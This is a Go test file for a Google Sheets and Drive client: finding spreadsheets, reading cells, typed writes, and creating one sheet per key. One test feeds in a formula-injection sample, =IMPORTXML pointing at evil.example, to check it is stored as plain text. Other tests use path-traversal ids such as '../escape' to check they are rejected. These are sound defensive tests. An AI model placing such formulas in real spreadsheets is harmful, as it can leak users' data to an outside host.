package google

import (
	"encoding/json"
	"net/http"
	"strings"
	"testing"
)

const sheetID = "1AbCdEfGhIjKlMnOpQrStUvWxYz0123456789abcd"

func newSheets(t *testing.T, routes map[string]func(http.ResponseWriter, *http.Request)) (*Sheets, *calendarFake) {
	t.Helper()
	c, f, tk := newCalendar(t, routes)
	return &Sheets{Tokens: tk, BaseURL: c.BaseURL, DriveBase: c.BaseURL}, f
}

func TestFindListsSpreadsheetsByNameNewestFirst(t *testing.T) {
	s, f := newSheets(t, map[string]func(http.ResponseWriter, *http.Request){
		"GET /drive/v3/files": answer(`{"files":[
			{"id":"` + sheetID + `","name":"Job Tracker","modifiedTime":"2026-12-10T08:00:00Z","owners":[{"emailAddress":"dev@example.com","me":true}]},
			{"id":"../escape","name":"bad"},
			{"id":"1ZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZ","name":"Team tracker","owners":[{"emailAddress":"lead@example.org"}]}]}`),
	})
	got, err := s.Find(bg, "dev@example.com", "it's \\ tracker", 5)
	if err != nil || len(got) != 2 || !got[0].Mine || got[1].Mine || got[1].Owner != "lead@example.org" {
		t.Fatalf("got %+v %v", got, err)
	}
	q := f.requests[0].URL.Query().Get("q")
	if !strings.Contains(q, `name contains 'it\'s \\ tracker'`) || !strings.Contains(q, "mimeType = '"+SpreadsheetMIME+"'") || !strings.Contains(q, "trashed = false") {
		t.Fatalf("query %q", q)
	}
}

func TestCellsReadsValuesFormulasDropdownsAndFormats(t *testing.T) {
	s, f := newSheets(t, map[string]func(http.ResponseWriter, *http.Request){
		"GET /v4/spreadsheets/" + sheetID: answer(`{"sheets":[{"data":[{"rowData":[
			{"values":[{"formattedValue":"Company","effectiveValue":{"stringValue":"Company"}},{"formattedValue":"Status","effectiveValue":{"stringValue":"Status"}}]},
			{"values":[{"formattedValue":"Acme","effectiveValue":{"stringValue":"Acme"}},
				{"formattedValue":"Applied","effectiveValue":{"stringValue":"Applied"},"dataValidation":{"condition":{"type":"ONE_OF_LIST","values":[{"userEnteredValue":"Applied"},{"userEnteredValue":"Rejected"}]}}},
				{"formattedValue":"8 Dec 2025","effectiveValue":{"numberValue":45999},"effectiveFormat":{"numberFormat":{"type":"DATE","pattern":"d mmm yyyy"}}},
				{"formattedValue":"4","userEnteredValue":{"formulaValue":"=TODAY()-C2"},"effectiveValue":{"numberValue":4}},
				{"dataValidation":{"condition":{"type":"BOOLEAN"}}}]}]}]}]}`),
	})
	grid, err := s.Cells(bg, "dev@example.com", sheetID, "Jobs '26", 200, 6)
	if err != nil || len(grid) != 2 {
		t.Fatalf("got %+v %v", grid, err)
	}
	row := grid[1]
	if strings.Join(row[1].Options, ",") != "Applied,Rejected" || *row[2].Number != 45999 || row[2].Format != "DATE" ||
		row[3].Formula != "=TODAY()-C2" || !row[4].Checkbox || !row[4].Empty() || row[0].Empty() {
		t.Fatalf("row %+v", row)
	}
	if got := f.requests[0].URL.Query().Get("ranges"); got != "'Jobs ''26'!A1:F200" {
		t.Fatalf("range %q", got)
	}
	if _, err := s.Cells(bg, "dev@example.com", "../x", "a", 1, 1); err == nil {
		t.Fatal("an id that is no id was asked for")
	}
}

func TestUpdateWritesTypedValuesNeverFormulasFromText(t *testing.T) {
	s, f := newSheets(t, map[string]func(http.ResponseWriter, *http.Request){
		"POST /v4/spreadsheets/" + sheetID + ":batchUpdate": answer(`{"replies":[{},{},{}]}`),
	})
	err := s.Update(bg, "dev@example.com", sheetID, []CellWrite{
		{Tab: 7, Row: 2, Col: 1, Value: String(`=IMPORTXML("http://evil.example","//a")`)},
		{Tab: 7, Row: 2, Col: 2, Value: Number(46027), FormatType: "DATE", FormatPattern: "d mmm yyyy"},
		{Tab: 7, Row: 2, Col: 3},
	})
	if err != nil {
		t.Fatal(err)
	}
	var body struct {
		Requests []struct {
			UpdateCells struct {
				Range  map[string]int `json:"range"`
				Fields string         `json:"fields"`
				Rows   []struct {
					Values []map[string]map[string]any `json:"values"`
				} `json:"rows"`
			} `json:"updateCells"`
		} `json:"requests"`
	}
	if err := json.Unmarshal([]byte(f.bodies[0]), &body); err != nil || len(body.Requests) != 3 {
		t.Fatalf("body %s %v", f.bodies[0], err)
	}
	first := body.Requests[0].UpdateCells
	if first.Rows[0].Values[0]["userEnteredValue"]["stringValue"] != `=IMPORTXML("http://evil.example","//a")` || first.Range["startRowIndex"] != 2 ||
		first.Range["endColumnIndex"] != 2 || first.Range["sheetId"] != 7 || first.Fields != "userEnteredValue" {
		t.Fatalf("text must go as a string: %+v", first)
	}
	if _, formula := first.Rows[0].Values[0]["userEnteredValue"]["formulaValue"]; formula {
		t.Fatal("text was sent as a formula")
	}
	if second := body.Requests[1].UpdateCells; second.Fields != "userEnteredValue,userEnteredFormat.numberFormat" ||
		second.Rows[0].Values[0]["userEnteredFormat"]["numberFormat"].(map[string]any)["type"] != "DATE" {
		t.Fatalf("a date goes with its format: %+v", second)
	}
	if third := body.Requests[2].UpdateCells; len(third.Rows[0].Values[0]) != 0 || third.Fields != "userEnteredValue" {
		t.Fatalf("an empty value clears the cell: %+v", third)
	}
}

func TestCreateMakesOneSheetPerKey(t *testing.T) {
	made := 0
	s, f := newSheets(t, map[string]func(http.ResponseWriter, *http.Request){
		"GET /drive/v3/files": func(w http.ResponseWriter, _ *http.Request) {
			if made == 0 {
				_, _ = w.Write([]byte(`{"files":[]}`))
				return
			}
			_, _ = w.Write([]byte(`{"files":[{"id":"` + sheetID + `","name":"Expenses"}]}`))
		},
		"POST /drive/v3/files": func(w http.ResponseWriter, _ *http.Request) {
			made++
			_, _ = w.Write([]byte(`{"id":"` + sheetID + `","name":"Expenses"}`))
		},
	})
	for range 2 {
		got, err := s.Create(bg, "dev@example.com", "abc123", "Expenses")
		if err != nil || got.ID != sheetID {
			t.Fatalf("got %+v %v", got, err)
		}
	}
	if made != 1 {
		t.Fatalf("made %d sheets for one key", made)
	}
	if q := f.requests[0].URL.Query().Get("q"); !strings.Contains(q, "appProperties has { key='kaya_key' and value='abc123' }") {
		t.Fatalf("query %q", q)
	}
	if !strings.Contains(f.bodies[1], `"mimeType":"`+SpreadsheetMIME+`"`) || !strings.Contains(f.bodies[1], `"kaya_key":"abc123"`) {
		t.Fatalf("create body %s", f.bodies[1])
	}
}

func TestColumnNames(t *testing.T) {
	for col, want := range map[int]string{0: "A", 25: "Z", 26: "AA", 51: "AZ", 52: "BA", 701: "ZZ", 702: "AAA"} {
		if got := ColumnName(col); got != want {
			t.Errorf("%d: %s, want %s", col, got, want)
		}
	}
}
